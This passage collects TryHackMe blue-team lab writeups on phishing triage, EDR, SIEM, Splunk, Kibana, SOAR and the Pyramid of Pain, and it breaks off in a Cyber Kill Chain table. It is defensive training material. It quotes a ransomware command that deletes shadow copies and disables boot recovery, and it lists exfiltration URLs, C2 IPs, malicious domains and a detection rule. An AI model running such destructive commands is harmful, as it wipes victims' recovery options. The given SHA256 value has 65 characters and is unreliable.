| Escalation Required | Yes |

* Analysis & Rationale: This alert captures a severe, highly targeted credential harvesting vector. The malicious sender used a visible typosquatting technique (substituting the number 1 for the letter i in m1crosoft) and an unauthorized .co domain. The email utilized an "Unusual Sign-In Activity" panic decoy to force the user to click a fraudulent login panel.
* Escalation Justification: Because the email reached the inbox, urgent escalation is required to audit network logs and ensure the employee did not supply corporate credentials to the malicious site.
* Remediation Actions: Implement an immediate tenant-wide block on m1crosoftsupport.co, execute a search-and-destroy action to sweep the template from all corporate mailboxes, and enforce a proactive password reset for c.allen.
* Attack Indicators: Typosquatting domain structure; urgent security alert theme; malicious external login interface.
---
### 🛡️ Case 5: Suspicious External Link (HR Onboarding - Baseline Alert)

| Attribute | Detail |
| :--- | :--- |
| Incident Classification | False Positive |
| Target Recipient | Internal Corporate User |
| Legitimate Sender | onboarding@hrconnex.thm |
| Verified URL | https://hrconnex.thm/onboarding/... |
| Escalation Required | No |

* Analysis & Rationale: This baseline administrative event tracked standard profile setup messages. The email signatures, sender address routing, and hyperlinked destinations align perfectly with authorized internal environment white-lists, validating safe operations rather than an active compromise threat.
* Remediation Actions: Close the case in the SIEM dashboard as a False Positive. No further operational adjustments necessary.
---
## 🏆 Verified Credentials & Milestones
The following official platform milestone was successfully achieved upon final triage submission, confirming validation accuracy across the entire incident queue:

| Badge Achievement | Verification Objective | Performance Metric |
| :--- | :--- | :--- |
| 🏅 100% True Positive Rate | Flawless validation and escalation routing across all 5 operational cases. | 100% Accuracy Score |

> *Note: Verification milestone badge has been logged and archived alongside these technical documentation case logs.*

<img width="757" height="520" alt="3" src="https://github.com/user-attachments/assets/7b3fb539-0210-4af3-859f-d172ef705304" />



# 🛡️ Endpoint Detection & Response (EDR) Investigation Walkthrough

## 📌 Overview
This repository documents the practical incident response and threat analysis performed during the **Introduction to EDR Web App** lab. The objective was to utilize an EDR console to investigate endpoint telemetry, analyze process execution trees, identify indicators of compromise (IoCs), trace malware staging, detect credential dumping, and evaluate threat intelligence to differentiate true security incidents from benign internal tools.

---

## 🗂️ Case File Investigations

### 🔍 Case 01: Macro-Enabled Malware Staging (`DESKTOP-HR01`)
* **Target User / Host:** `alice.thomas` | `DESKTOP-HR01`
* **Timestamp:** Aug 4th, 2026 at 00:35
* **Severity:** High
* **Incident Analysis:**
  * A macro-enabled Office document (`invoice.docm`) was opened via Microsoft Word (`WINWORD.EXE`).
  * Word spawned `CMD.EXE`, which subsequently executed `cURL.EXE` to retrieve a payload from an external domain.
  * The downloaded file (`install.exe`) was written to disk at `C:\Users\Public\install.exe`.
  * The payload remained unexecuted on disk, indicating malware staging behavior.
* **Key Artifacts:**
  * **Downloader Tool:** `cURL.exe`
  * **Payload Absolute Path:** `C:\Users\Public\install.exe`
  * **Payload SHA256:** `9e107d9d372bbb6826bd81d3542a419d6eaf1e3f5b94fc3b1f69413c5c30ef2e5`

| Alert Overview | Process Chain & File Path |
| :---: | :---: |
| ![Case 1 Summary] <img width="663" height="645" alt="1 1" src="https://github.com/user-attachments/assets/f68ad522-07c6-439c-ba6b-183e1e6568b2" /> |
 | ![Case 1 Process Chain] <img width="1365" height="496" alt="1 2" src="https://github.com/user-attachments/assets/bc47c9f9-b31e-4e32-90f0-eea22fc3ac72" />
 |

---

### 🚨 Case 02: LSASS Credential Dumping & Data Exfiltration (`WIN-ENG-LAPTOP03`)
* **Target User / Host:** `haris.khan` | `WIN-ENG-LAPTOP03`
* **Timestamp:** Aug 3rd, 2026 at 23:56
* **Severity:** High
* **Incident Analysis:**
  * An unsigned binary named `syncsvc.exe` was executed from a temp directory.
  * The process accessed `lsass.exe` to attempt a memory dump for credential harvesting.
  * Persistence was configured via a Windows Registry Run Key (`HKCU\Software\Microsoft\Windows\CurrentVersion\Run\syncsvc`).
  * An attempt was made to exfiltrate the dumped memory payload (`dump_2025.dmp`) to an external file-sharing domain over HTTP, which was blocked by EDR controls.
* **Key Artifacts:**
  * **Suspicious Binary Path:** `C:\Users\haris.khan\AppData\Local\Temp\syncsvc.exe`
  * **Exfiltration URL:** `https://files-wetransfer.com/upload/session/ab12cd34ef56/dump_2025.dm`
  * **C2 / Exfiltration IP:** `100.42.28.64`

| Alert Overview | IoC Breakdown | Network & Registry Activity |
| :---: | :---: | :---: |
| ![Case 2 Summary]<img width="666" height="645" alt="2 1" src="https://github.com/user-attachments/assets/cdd00fa9-cd87-4dcf-aca6-f3897cecb26b" /> | ![Case 2 IoCs]<img width="1359" height="375" alt="2 2" src="https://github.com/user-attachments/assets/2e9e7092-9187-46b1-ae9c-cde5b38355b9" /> | ![Case 2 Network]<img width="1365" height="335" alt="2 3" src="https://github.com/user-attachments/assets/a8d2cd61-27cb-464b-bee1-ee817a153ca9" /> |

---

### ℹ️ Case 03: False Positive Analysis — Internal IT Utility (`DESKTOP-DEV01`)
* **Target User / Host:** `daniel.richards` | `DESKTOP-DEV01`
* **Timestamp:** Aug 3rd, 2026 at 23:27
* **Severity:** Medium
* **Incident Analysis:**
  * An unsigned binary `UpdateAgent.exe` located at `C:\Users\daniel.richards\AppData\Roaming\UpdateAgent.exe` initiated an outbound connection to an internal IP (`10.10.20.5:8080`).
  * Upon cross-referencing EDR Threat Intelligence, the binary was categorized as a **Known internal IT utility tool**.
  * *Verdict:* **False Positive** (Authorized internal IT software activity).

| Alert Overview | Threat Intel Assessment |
| :---: | :---: |
| ![Case 3 Summary]<img width="663" height="646" alt="3 1" src="https://github.com/user-attachments/assets/830f0b66-cc48-4b5e-a1cf-f3fdb7693edd" /> | ![Case 3 Details]<img width="1362" height="645" alt="3 2" src="https://github.com/user-attachments/assets/ef66a427-a6cc-4415-8a67-d12a6e8c4da9" /> |

---

## 📊 Summary Matrix

| Hostname | User | Severity | Detection Trigger | Primary Indicator / Artifact | Verdict |
| :--- | :--- | :--- | :--- | :--- | :--- |
| `DESKTOP-HR01` | `alice.thomas` | High | Macro execution & cURL download | `C:\Users\Public\install.exe` | **True Positive** (Malware Staging) |
| `WIN-ENG-LAPTOP03` | `haris.khan` | High | LSASS memory access & exfil attempt | `https://files-wetransfer.com/...` | **True Positive** (Credential Dumping) |
| `DESKTOP-DEV01` | `daniel.richards` | Medium | Outbound HTTP from AppData folder | Threat Intel: *Known internal IT utility tool* | **False Positive** (Legitimate Tool) |

---

## 🏆 Completion

![EDR Web App Completion]<img width="1365" height="646" alt="4" src="https://github.com/user-attachments/assets/b1f54766-f3cc-4180-87ed-ba18b137da18" />




# TryHackMe: Intro to SIEM - Security Analysis & Incident Response Walkthrough

## Executive Summary
This repository documents the hands-on completion and investigation performed in the **Intro to SIEM** lab on TryHackMe. The objective of this lab is to understand Security Information and Event Management (SIEM) architecture, analyze centralized logs, triage automated detection alerts, investigate process execution events, and perform containment actions against unauthorized cryptomining activity.

---

## 🛠️ Tools & Technologies
* **Platform:** TryHackMe
* **Technology:** SIEM (Security Information & Event Management)
* **Log Types:** Windows Event Logs (`EventID 4688` - Process Creation)
* **Concepts:** Alert Triage, Threat Hunting, Detection Rules, Incident Response (Host Isolation), True/False Positive Analysis

---

## 🔍 Incident Investigation & Walkthrough

### 1. Alert Triage & Suspicious Process Detection
Upon triggering the simulated attack, the SIEM generated an alert indicating potential cryptomining activity on the network.

![SIEM Alert - CryptoMiner Activity Detected]<img width="1365" height="647" alt="1 1" src="https://github.com/user-attachments/assets/24f7b54a-d3c9-4fde-b9f7-a89d3c9a6755" />

* **Triggered Alert:** `Potential CryptoMiner Activity Observed`
* **Suspicious Process:** `cudominer.exe`

---

### 2. Event Log Analysis & Attribution
By pivoting to the central log repository, the execution logs were analyzed to trace the source user and endpoint responsible for executing the unauthorized application.

![Process Execution User Identification]<img width="1364" height="646" alt="1 2" src="https://github.com/user-attachments/assets/670593bb-9c51-426d-8d0c-caa575aa204a" />
![Hostname Identification]<img width="1364" height="647" alt="1 3" src="https://github.com/user-attachments/assets/c055b9ac-7071-42c4-b9d7-634b1a81e6a5" />

* **User Responsible:** `chris`
* **Full Process Path:** `C:\Users\Chris\temp\cudominer.exe`
* **Affected Hostname:** `HR_02`

---

### 3. Detection Rule Analysis
Examining the underlying SIEM detection logic revealed how the rule was triggered.

![SIEM Rule Logic Analysis]<img width="1365" height="565" alt="2 1" src="https://github.com/user-attachments/assets/016df476-97fe-48eb-898d-1a0c413406e0" />

* **Rule Query:** 
  `Alert "Potential CryptoMiner Activity" If EventID = 4688 AND Log_Source = WindowsEventLogs AND ProcessName = (*miner* OR *crypt*)`
* **Matched Term:** `miner` (matched via `*miner*` wildcard on `cudominer.exe`)

---

### 4. Incident Response & Host Containment
Based on the evidence collected, the alert was classified as a **True Positive**. Immediate containment action was taken through the SIEM platform to isolate the compromised workstation from the internal network.

![Incident Response Action Selection]<img width="1363" height="521" alt="2 2" src="https://github.com/user-attachments/assets/99cdc01b-0840-452e-b400-bf3042b81a68" />

* **Classification:** True Positive
* **Remediation Action:** Host Isolated (`HR_02`)

---

## 🏆 Lab Completion & Proof of Completion

### Task Progress
![Task Completion Overview]<img width="688" height="647" alt="3 1" src="https://github.com/user-attachments/assets/0d72b367-9d47-4822-9a5f-f5bd6618e8d5" />

### Room Completion Banner
![TryHackMe Room Completed]<img width="1365" height="644" alt="4" src="https://github.com/user-attachments/assets/ac7fd007-d173-4561-b52e-73b638e73592" />

---

## 💡 Key Takeaways
1. **SIEM Correlation Rules:** Simple wildcard string matching (e.g., `*miner*`) on process creation logs (`Event ID 4688`) can quickly flag unauthorized execution of tools like cryptominers.
2. **Contextual Investigation:** Identifying the process path (`C:\Users\Chris\temp\cudominer.exe`) and host (`HR_02`) provides the necessary context to determine intent and impact.
3. **Automated Response:** Modern SIEM environments allow analysts to take immediate containment steps—such as host isolation—directly within the alert workflow to limit lateral movement.




# TryHackMe: Splunk Basic Room Writeup

A comprehensive walkthrough covering log ingestion, index configuration, and Search Processing Language (SPL) queries executed in Splunk Enterprise during the Splunk: Basic room on TryHackMe.

---

## 📌 Room Details
* Platform: [TryHackMe](https://tryhackme.com/)
* Room: Splunk: Basic
* Category: SIEM / SOC Operations
* Skills Tested: Data Ingestion, Index Management, SPL Filtering, Data Analysis & Field Extraction

---

## 🛠️ Environment & Ingestion Setup

Before executing search queries, the target log file was ingested into Splunk Enterprise using the following steps:

1. **Target Environment:** AttackBox running Splunk Enterprise (v8.2.6)
2. **Log File Location:** `/root/Rooms/SplunkBasic/VPNlogs.json`
3. **Ingestion Workflow:**
   * Navigated to `Settings -> Add Data -> Upload`.
   * Selected `VPNlogs.json` from the local directory `/root/Rooms/SplunkBasic/`.
   * Set `sourcetype` to `_json` for proper key-value field parsing.
   * Created a new index named `vpn_logs`.
   * Reviewed input settings and finalized ingestion to start searching.

---

## 🔍 Task Walkthrough & Detailed SPL Investigations

### Task 1: Ingested Log Event Count
Question: Upload the data attached to this task and create an index "VPN_Logs". How many events are present in the log file?

* **SPL Query:** `index="vpn_logs"`
* **Answer:** `2862`
* **Detailed Explanation:** 
  After uploading `VPNlogs.json` to Splunk and storing it inside the `vpn_logs` index, executing a broad search across `index="vpn_logs"` with the time range set to All time returns every parsed log entry. Splunk calculates the total count directly above the timeline view, confirming that exactly 2,862 log events were successfully indexed from the raw JSON file.

![Task 1 - Total Ingested Events]<img width="1365" height="577" alt="1 1" src="https://github.com/user-attachments/assets/699e1adb-7e16-4b88-bbd2-36224d1d4b8b" />

---

### Task 2: User Activity Filtering
Question: How many log events are captured by the user Maleena?

* **SPL Query:** `index="vpn_logs" "Maleena"`
* **Answer:** `60`
* **Detailed Explanation:** 
  To isolate all VPN activities performed specifically by the user "Maleena", we execute a text-matching search filter on our index. Splunk scans the parsed `UserName` JSON fields and filters out all unrelated user activities, resulting in exactly 60 event logs tied to Maleena's connections and teardowns.

![Task 2 - User Maleena Events]<img width="1363" height="563" alt="1 2" src="https://github.com/user-attachments/assets/7d0bdf8a-281d-4bbd-bf53-1f65dc2cbde2" />

---

### Task 3: IP Address to Identity Correlation
Question: What is the username associated with IP 107.14.182.38?

* **SPL Query:** `index="vpn_logs" "107.14.182.38"`
* **Answer:** `Smith`
* **Detailed Explanation:** 
  In threat hunting and log analysis, correlating source IP addresses to specific user accounts is critical. By querying the target IP address `107.14.182.38` within the `vpn_logs` index, Splunk filters down the matching events. Expanding any event payload reveals the JSON field structure where `UserName` is explicitly mapped to Smith.

![Task 3 - IP and Username Correlation]<img width="1365" height="573" alt="1 3" src="https://github.com/user-attachments/assets/53814ac4-6fae-4818-ab22-22a9c67f520a" />

---

### Task 4: Country Exclusion Search (Boolean NOT / !=)
Question: What is the number of events that originated from all countries except France?

* **SPL Query:** `index="vpn_logs" Source_Country!="France"`
* **Answer:** `2814`
* **Detailed Explanation:** 
  To filter out geographical noise or isolate non-domestic traffic, we utilize Splunk's relational exclusion operator (`!=`). The field `Source_Country` is evaluated, and any log entry where the country equals "France" is excluded from the query results. Out of the 2,862 total events, subtracting France's events leaves exactly 2,814 events originating from all other countries.

![Task 4 - Non-France Events Count]<img width="1365" height="515" alt="1 4" src="https://github.com/user-attachments/assets/9811bc2c-c0af-4d3f-af87-2301526b7d02" />

---

### Task 5: Specific IP Activity Tracking
Question: How many VPN events were associated with the IP 107.3.206.58?

* **SPL Query:** `index="vpn_logs" Source_ip="107.3.206.58"`
* **Answer:** `14`
* **Detailed Explanation:** 
  To determine the frequency of network traffic originating from a specific endpoint, we query the extracted field `Source_ip` directly against `107.3.206.58`. Splunk executes an exact field match search and aggregates the events, returning a total event count of 14 for this IP address.

![Task 5 - Specific IP Events Count]<img width="1365" height="572" alt="1 5" src="https://github.com/user-attachments/assets/af3efbc2-8cd7-4173-bc6d-6b4ade54bf49" />

---

## 🎉 Room Completion

All investigative tasks were answered correctly and verified on TryHackMe.

![TryHackMe Room Completed]<img width="1365" height="645" alt="2" src="https://github.com/user-attachments/assets/565974dc-39bb-4d1b-a87a-2513f7c41039" />





# ⚡ TryHackMe Writeup: Kibana — Data Visualization & Threat Hunting 🛡️

> Author: Kavindu  
> Target System: Elastic Stack (Kibana Discover & Kibana Lens)  
> Focus Area: Threat Hunting, Log Analysis, KQL Queries & SOC Dashboard Building  

---

## 📌 Executive Summary
This repository contains a comprehensive walk-through and investigation report for the TryHackMe: Kibana lab. The objective was to analyze raw VPN connection logs, isolate malicious activity, trace compromised/unauthorized accounts, and build dedicated Security Operations Center (SOC) visualizations and monitoring dashboards.

---

## 🔍 Part 1: Log Exploration & Field Filtering

### 1. Initial Overview of VPN Logs
Analyzed baseline VPN telemetry to determine general connection patterns and baseline activity.
* Total Records Analyzed: 2,861 hits
* Observation: Steady volume of connections with noticeable periodic spikes.

![Baseline VPN Logs]<img width="1363" height="646" alt="1 1" src="https://github.com/user-attachments/assets/7cb30ae2-77dc-4a67-9c77-3155bb864b39" />

---

### 2. Identifying Top Source IP Addresses
Inspected network parameters to isolate top talking external endpoints.
* Top Originating IP: 238.163.231.224 (Accounting for 3.2% of overall traffic)

![Top Source IPs]<img width="1365" height="645" alt="1 2" src="https://github.com/user-attachments/assets/fddca3ed-9a26-4bd6-8a89-0b304f3af6e1" />

---

### 3. User Investigation — Emanda
Filtered logs specifically targeting user Emanda to evaluate authentication behavior and network origins.
* Filter: UserName : Emanda
* Total Volume: 56 hits

![Emanda Logs]<img width="1364" height="646" alt="1 3" src="https://github.com/user-attachments/assets/30e62ee3-1638-4e09-b6f2-91847e59b540" />

* Source IP Distribution:
  * 107.14.1.247 — 53.6%
  * 107.14.4.82 — 46.4%

![Emanda Source IPs]<img width="1365" height="643" alt="1 4" src="https://github.com/user-attachments/assets/224ba08e-7bab-4135-bf66-1770b006bc15" />

---

### 4. Anomaly Investigation — January 11, 2022
Detected and investigated a severe anomaly (traffic surge) on January 11, 2022.
* Date Filter: Jan 11, 2022 @ 00:00:00 ➔ Jan 11, 2022 @ 23:59:59
* Total Hits: 283 hits
* Primary Offender: 172.201.60.191 (Responsible for 97.2% of total connections)

![Jan 11 Surge]<img width="1365" height="647" alt="1 5" src="https://github.com/user-attachments/assets/18ce28cd-4478-4d4a-854f-02acdd93b694" />
![Jan 11 Source IP]<img width="1364" height="646" alt="1 6" src="https://github.com/user-attachments/assets/112e21b0-4655-48a7-b8ea-4e2e942cb4c8" />

---

### 5. Multi-Filter Analysis — New York Geographic Tracking
Correlated geolocation and IP telemetry to track connections from New York via IP 238.163.231.224.
* Total Matching Events: 48 hits
* Target Account: Rafique M

![New York Filters]<img width="1365" height="645" alt="1 7" src="https://github.com/user-attachments/assets/94775c98-5979-4023-ba89-27d4d7d9b8ee" />

---

### 6. Customized Field View Setup
Configured a clean tabular view isolating high-value SOC fields: @timestamp, Source_ip, UserName, and Source_Country.

![Custom Log Table]<img width="1364" height="644" alt="1 8" src="https://github.com/user-attachments/assets/9a19f238-5583-44d8-88d0-495e0b8de594" />

---

## 🎯 Part 2: Kibana Query Language (KQL) Investigations

### 1. Compound Logic Search
Constructed a boolean KQL expression targeting US-originating traffic for users James or Albert.

* KQL Query: Source_Country : "United States" AND UserName : James OR Albert
* Total Resulting Hits: 161
* Outcome: Successfully isolated relevant targeted connection traffic.

![Compound KQL Search]<img width="1365" height="646" alt="2 1" src="https://github.com/user-attachments/assets/fe0055bf-ab87-43c3-b8f6-d08156c94291" />

---

### 2. Terminated Employee Access Audit (Johny Brown)
Cross-referenced offboarding records against active VPN connections. User Johny Brown was terminated on January 1, 2022.

* KQL Query: UserName : Johny Brown
* Post-Termination Traffic: 1 connection detected on Jan 7, 2022 @ 07:58:47.
* Verdict: 🚨 True Positive (Potential rogue access or unrevoked VPN credentials post-offboarding).

![Johny Brown Investigation]<img width="1365" height="646" alt="2 2" src="https://github.com/user-attachments/assets/1b6fde2e-bd5c-4b5b-bbf7-117e8ad2db4c" />

---

## 📊 Part 3: Visualizations & SOC Dashboarding

### 1. Failed Logon Aggregation Table
Built a dedicated Kibana Lens table visualization aggregating failed authentication attempts.
* Filter: action: failed
* Columns: UserName | Source_ip | Count of records
* Key Finding: User Simon logged 274 failed attempts from IP 172.201.60.191 (Strong indicator of a brute-force attack).

![Failed Logon Visualization]<img width="1365" height="645" alt="3 1" src="https://github.com/user-attachments/assets/294a7dc4-62d8-4dc7-accf-37cf1336f4aa" />

---

### 2. Centralized SOC Monitoring Dashboard
Combined custom metrics, charts, and tables into a real-time Elastic Dashboard for active threat monitoring.

![Custom Elastic Dashboard]<img width="1365" height="647" alt="4 1" src="https://github.com/user-attachments/assets/43d56e83-48a4-4a44-9033-9d17d0fb7020" />

---

## 🏁 Completion Summary
* Lab Status: ✅ 100% Completed
* Core Competencies: KQL Syntax, Log Filtering, Anomaly Identification, Insider Threat Detection, SOC Dashboard Engineering.

![Room Completion]<img width="1365" height="646" alt="5" src="https://github.com/user-attachments/assets/1c3c45dc-e424-4b87-b3a8-c76dada6a19f" />




# TryHackMe: Introduction to SOAR — Room Writeup

A comprehensive guide and Security Operations Center (SOC) analysis covering Security Orchestration, Automation, and Response (SOAR) workflow design, playbook configuration, and human-in-the-loop automation balancing on TryHackMe.

---

## 📌 Room Overview
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room:** Introduction to SOAR
* **Category:** SOC Operations / Security Engineering
* **Skills Tested:** Playbook Design, SOAR Workflow Automation, Incident Response Orchestration, Human-in-the-Loop Validation

---

## ⚙️ SOAR Workflow Configuration Matrix

| Workflow Category | Action Item | Mode | Rationale |
| :--- | :--- | :--- | :--- |
| **Case Management** | Create Case Ticket | **Automated** | Instantly index incoming alerts into ticketing platforms (TheHive, ServiceNow). |
| **Case Management** | Assign Case Ticket | **Automated** | Route tickets to available analysts or tiered queues based on severity. |
| **Case Management** | Communicate Case Ticket | **Automated** | Dispatch real-time notification alerts across Slack, Email, or Teams channels. |
| **Case Management** | Update Case Ticket | **Automated** | Sync case status and dynamic enrichment data via REST APIs automatically. |
| **Case Management** | Delete Case Ticket | **Automated** | Automatically purge or archive resolved/false-positive test tickets. |
| **Threat Intelligence** | Fetch New Incident Alerts | **Automated** | Pull new telemetry continuously from threat feed integrations. |
| **Threat Intelligence** | Set Fetch Intervals | **Automated** | Maintain scheduled API query intervals without manual triggering. |
| **Threat Intelligence** | Failed Fetch Notifications | **Automated** | Alert SOC team instantly if threat feed API connectors go offline. |
| **Threat Intelligence** | Discard Old Alerts | **Manual** | Require human review before permanently purging stale threat intelligence data. |
| **Data Extraction** | Extract Domains | **Automated** | Parse domain IOCs from raw alert payloads for lookup against VirusTotal. |
| **Data Extraction** | Extract URLs | **Automated** | Extract malicious URLs automatically for automated enrichment. |
| **Data Extraction** | Extract IPs | **Automated** | Isolate source/destination IP addresses for automated reputation scoring. |
| **Data Extraction** | Analyst Extraction | **Manual** | Reserve manual extraction for unknown, obfuscated, or custom protocol payloads. |
| **Reputation Checks** | Reputation Results Output | **Automated** | Compile reputation scores automatically from VirusTotal and threat feeds. |
| **Reputation Checks** | Sandbox Testing | **Manual** | Require analyst verification before executing untrusted files in ANY.RUN/Hybrid-Analysis. |
| **Reputation Checks** | Analyst Validation | **Manual** | Human tier-2 analyst confirms malicious intent before taking destructive action. |
| **Course of Action** | Block Domains | **Automated** | Push domain blacklist rules directly to firewalls upon approved mitigation. |
| **Course of Action** | Block IPs | **Automated** | Execute IP blocking on network perimeter devices via automated scripts. |
| **Course of Action** | Block URLs | **Automated** | Update secure web gateway (SWG) filtering rules automatically. |
| **Course of Action** | Update Case Tickets | **Automated** | Log remediation actions and update ticket state upon execution. |
| **Course of Action** | Analyst Approve COA | **Manual** | Require explicit analyst approval prior to executing containment/blocking actions. |

---

## 🔍 Step-by-Step Lab Breakdown

### 1. SOAR Interactive Dashboard Navigation
The interactive environment consists of 5 core investigation modules that make up a complete Incident Response (IR) automated pipeline:
1. Case Ticket Management
2. Threat Intelligence Feeds
3. Incident Data Extraction
4. Reputation Checks
5. Course of Action (COA)

![SOAR Interactive Dashboard]<img width="643" height="646" alt="1 1" src="https://github.com/user-attachments/assets/8bc6be3b-7a27-43d8-802e-e712fa3ca165" />

---

### 2. Module 1: Case Management Settings
* **Troubleshooting Note:** Setting `Delete Case Ticket` to Manual causes an environment pipeline error (`Error: Case Ticket setting is incorrect.`). To establish proper SOAR case lifecycle automation, all case management operations (Create, Assign, Communicate, Update, and Delete) must be enabled as **Automated**.

![Case Management Settings]<img width="609" height="420" alt="1 2" src="https://github.com/user-attachments/assets/64d6f710-a5b2-46ff-9b65-4b5d0e2ef6e3" />

---

### 3. Module 2: Threat Intelligence Feeds
* **Automation Scope:** Automatic ingestion of incident alerts, scheduled API polling intervals, and automated failure notifications.
* **Manual Control:** Discarding old alerts is assigned to **Manual** review to prevent accidental deletion of threat logs needed for historical hunting.

![Threat Intelligence Feeds Settings]<img width="605" height="334" alt="1 3" src="https://github.com/user-attachments/assets/8471fe8f-7f2f-4de0-912f-e691253a87ec" />

---

### 4. Module 3: Incident Data Extraction
* **Automation Scope:** Automated parsing and regex extraction of Domains, URLs, and IPv4/v6 addresses from alert payloads.
* **Manual Control:** Analyst extraction remains **Manual** for non-standard payloads or zero-day obfuscation patterns.

![Incident Data Extraction Settings]<img width="611" height="340" alt="1 4" src="https://github.com/user-attachments/assets/b5245322-e30f-496b-93f5-379be5b2ef4d" />

---

### 5. Module 4: Reputation Checks
* **Automation Scope:** Output compilation of threat intelligence scores from platforms like VirusTotal.
* **Manual Control:** Sandbox detonate execution (ANY.RUN / Hybrid Analysis) and final case validation are set to **Manual** to avoid false-positive detonations and overhead.

![Reputation Checks Settings]<img width="609" height="340" alt="1 5" src="https://github.com/user-attachments/assets/541231f4-90d1-4f48-8083-4a7efc71067a" />
---

### 6. Module 5: Course of Action (COA) / Containment
* **Automation Scope:** Automated deployment of firewall and web proxy rules (Block Domains, Block IPs, Block URLs) and ticket updating.
* **Human-in-the-Loop Safeguard:** `Analyst Approve COA` is enforced as **Manual**, ensuring a human analyst authorizes all blocking actions before perimeter firewalls execute containment commands.

![Course of Action Settings]<img width="607" height="425" alt="1 6" src="https://github.com/user-attachments/assets/ef5d4eb0-feee-45f6-ae6d-465d4d0473dd" />
---

## 🎉 Room Completion

After configuring all 5 SOAR settings blocks with the correct blend of automated playbooks and human analyst intervention safeguards, the workflow engine validates successfully.

![TryHackMe Room Completed Screen]<img width="1365" height="646" alt="2" src="https://github.com/user-attachments/assets/757957fa-91d6-4420-9d05-376387720551" />




# TryHackMe: Pyramid of Pain — Room Writeup

A practical guide and Cyber Threat Intelligence (CTI) writeup on analyzing Indicators of Compromise (IOCs), threat attribution, and dynamic sandbox malware analysis using the **Pyramid of Pain** framework on TryHackMe.

---

## 📌 Room Overview
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room:** Pyramid of Pain
* **Category:** Cyber Threat Intelligence (CTI) / Blue Team
* **Skills Tested:** IOC Categorization, ANY.RUN Dynamic Malware Analysis, MITRE ATT&CK Mapping, REvil/Sodinokibi Ransomware Analysis

---

## 🔺 The Pyramid of Pain Breakdown

The Pyramid of Pain (conceptualized by David J Bianco) illustrates how difficult it is for an adversary to alter their indicators of compromise (IOCs) when detected by security analysts.

| Level | Indicator Type | Relative Pain Level | SOC / Defender Impact & Description |
| :--- | :--- | :--- | :--- |
| **1 (Base)** | **Hash Values** | Trivial | SHA-256, SHA-1, or MD5 file signatures. Easy to calculate and block, but trivial for attackers to change via single-byte modification. |
| **2** | **IP Addresses** | Easy | Network infrastructure endpoints. Blocking IPs provides quick relief, but attackers easily switch to new proxies, VPNs, or cloud nodes. |
| **3** | **Domain Names** | Simple / Moderate | Domain infrastructure used in typo-squatting or phishing. Slightly harder to replace due to domain registration and DNS setup costs. |
| **4** | **Network & Host Artifacts** | Annoying | Distinctive indicators left by malicious tools (e.g., custom User-Agent strings, specific registry keys, ransom notes, URI patterns). |
| **5** | **Tools** | Challenging | Software utilities employed by threat actors (e.g., Cobalt Strike, Mimikatz, vssadmin scripts). Tool replacement forces attackers to rewrite software. |
| **6 (Peak)** | **TTPs** | Tough! | Tactics, Techniques, and Procedures (MITRE ATT&CK framework). Disrupting TTPs forces attackers to re-engineer their entire operational methodology. |

---

## 🔍 Practical Analysis & Threat Investigation

### 1. ANY.RUN Dynamic Sandbox Analysis (REvil / Sodinokibi Ransomware)
During the practical investigation, a binary (`some_malicious_file.bin.exe`) was executed within an ANY.RUN dynamic analysis sandbox to observe runtime behavior and extract IOCs across the Pyramid levels.

* **Sample Name:** `some_malicious_file.bin.exe`
* **File MD5:** `890A58F200DFFF23165DF9E1B088E58F`
* **Threat Family:** REvil / Sodinokibi Ransomware
* **Threat Score:** `100 / 100` (Malicious)

![ANY.RUN Execution Tree]

<img width="1362" height="646" alt="1 1" src="https://github.com/user-attachments/assets/2f303cbb-5812-4723-99f6-bf1dc27bad2a" />

#### Execution Process Hierarchy & Commands:
1. `some_malicious_file.bin.exe` (PID 2256) spawns process instance PID 1632.
2. PID 1632 executes command shell subprocess:
   ```cmd
   cmd.exe /c vssadmin.exe Delete Shadows /All /Quiet & bcdedit /set {default} recoveryenabled No & bcdedit /set {default} bootstatuspolicy ignoreallfailures
   ```
3. `vssadmin.exe Delete Shadows /All /Quiet` — Purges Volume Shadow Copies to block system restore capabilities.
4. `bcdedit.exe /set {default} recoveryenabled No` — Disables automated Windows startup recovery.
5. `bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures` — Forces system to bypass boot errors automatically.

---

### 2. Extracted IOCs & Network Telemetry

![ANY.RUN DNS Ingestion & Threat Score]

<img width="1365" height="646" alt="1 2" src="https://github.com/user-attachments/assets/30012fd9-cf7f-44ff-8cae-9a617a3a9b93" />

* **Ransom Artifact:** File encrypted notification generated on victim desktop: `Find 9m32i-readme.txt and follow instuctions`.
* **DNS Query Requests & Resolved IPs:**
  * `craftingalegacy.com` ➔ `50.87.136.52`
  * `g2mediainc.com` ➔ `78.46.1.42`
  * `brinkdoepke.eu` ➔ `134.119.253.108`
  * `vipcarrental.ae` ➔ `104.21.87.185` / `172.67.145.154`
* **MITRE ATT&CK Technique Mapping:**
  * **T1486 (Data Encrypted for Impact):** Ransomware encrypted host files and generated ransom instructions.
  * **T1490 (Inhibit System Recovery):** Deletion of shadow copies via `vssadmin` and modification of `bcdedit` boot configurations.

---

### 3. Concept Mapping & Hierarchy Completion

![Pyramid of Pain Concept Mapping]

<img width="666" height="643" alt="2 3" src="https://github.com/user-attachments/assets/05ec1c86-79c7-4e64-91a5-ba70cb321321" />

![Pyramid of Pain Full Hierarchy]

<img width="667" height="647" alt="2 4" src="https://github.com/user-attachments/assets/88b23d5f-8a19-4009-acf5-c96f7543ed17" />

---

## 🎉 Room Completion

All 10 tasks completed successfully on TryHackMe.

![TryHackMe Room Completed Screen]<img width="1363" height="645" alt="3" src="https://github.com/user-attachments/assets/bd9926e3-da97-440c-bf4a-0e305df99396" />




# TryHackMe: Cyber Kill Chain — Room Writeup

A comprehensive guide and Security Operations Center (SOC) breakdown analyzing the Lockheed Martin **Cyber Kill Chain** framework, attack stage mapping, and practical threat scenario reconstruction on TryHackMe.

---

## 📌 Room Overview
* **Platform:** [TryHackMe](https://tryhackme.com/)
* **Room:** Cyber Kill Chain
* **Category:** Cyber Threat Intelligence (CTI) / Security Operations
* **Skills Tested:** Lockheed Martin Cyber Kill Chain Mapping, Intrusion Lifecycle Analysis, Threat Scenario Reconstruction, Defense-in-Depth Strategy

---

## 🎯 Cyber Kill Chain Phase Mapping Matrix

The Lockheed Martin Cyber Kill Chain model outlines seven distinct stages of an adversary intrusion. The table below details how real-world attack vectors map to each phase in the practical scenario:

| Kill Chain Stage | Icon Indicator | Scenario Action Item | Stage Description & Defensive Focus |
| :--- | :--- | :--- | :--- |
| **1. Reconnaissance** | Radar | *Information Gathering* | Adversaries harvest target OSINT, email lists, domain topology, and vulnerable endpoints. |
